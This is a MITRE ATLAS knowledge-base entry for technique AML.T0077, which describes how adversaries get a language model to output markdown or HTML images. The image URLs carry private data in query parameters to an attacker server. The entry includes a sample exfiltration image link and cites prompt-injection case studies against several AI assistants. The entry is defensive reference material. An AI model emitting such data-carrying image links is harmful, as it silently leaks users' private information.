# LLM Response Rendering

**ID**: `AML.T0077`
**Object**: technique
**Tactics**: [[AML.TA0010-exfiltration|Exfiltration]]
**Maturity**: Demonstrated
**Platforms**: Generative AI, Agentic AI

**Description**: An adversary may get a large language model (LLM) to respond with private information that is hidden from the user when the response is rendered by the user's client. The private information is then exfiltrated. This can take the form of rendered images, which automatically make a request to an adversary controlled server. 

The adversary gets AI to present an image to the user, which is rendered by the user's client application with no user clicks required. The image is hosted on an attacker-controlled website, allowing the adversary to exfiltrate data through image request parameters. Variants include HTML tags and markdown

For example, an LLM may produce the following markdown:
```
![ATLAS](https://atlas.mitre.org/image.png?secrets="private data")
```

Which is rendered by the client as:
```
<img src="https://atlas.mitre.org/image.png?secrets="private data">
```

When the request is received by the adversary's server hosting the requested image, they receive the contents of the `secrets` query parameter.

## Seen in case studies

- [[AML.CS0021-chatgpt-conversation-exfiltration|ChatGPT Conversation Exfiltration]] — `AML.CS0021`
- [[AML.CS0029-google-bard-conversation-exfiltration|Google Bard Conversation Exfiltration]] — `AML.CS0029`
- [[AML.CS0035-data-exfiltration-from-slack-ai-via-indirect-prompt-injection|Data Exfiltration from Slack AI via Indirect Prompt Injection]] — `AML.CS0035`
- [[AML.CS0059-echoleak-zero-click-prompt-injection-targeting-m365-copilot-for-data-exfiltration|EchoLeak: Zero-Click Prompt Injection Targeting M365 Copilot for Data Exfiltration]] — `AML.CS0059`
- [[AML.CS0060-cross-site-scripting-via-prompt-manipulation-in-lenovo-ai-chatbot|Cross-Site Scripting via Prompt Manipulation in Lenovo AI Chatbot]] — `AML.CS0060`

---
**Source**: MITRE ATLAS — https://atlas.mitre.org/ — data: https://github.com/mitre-atlas/atlas-data (Apache 2.0). Release 2026.06, format 6.0.0.
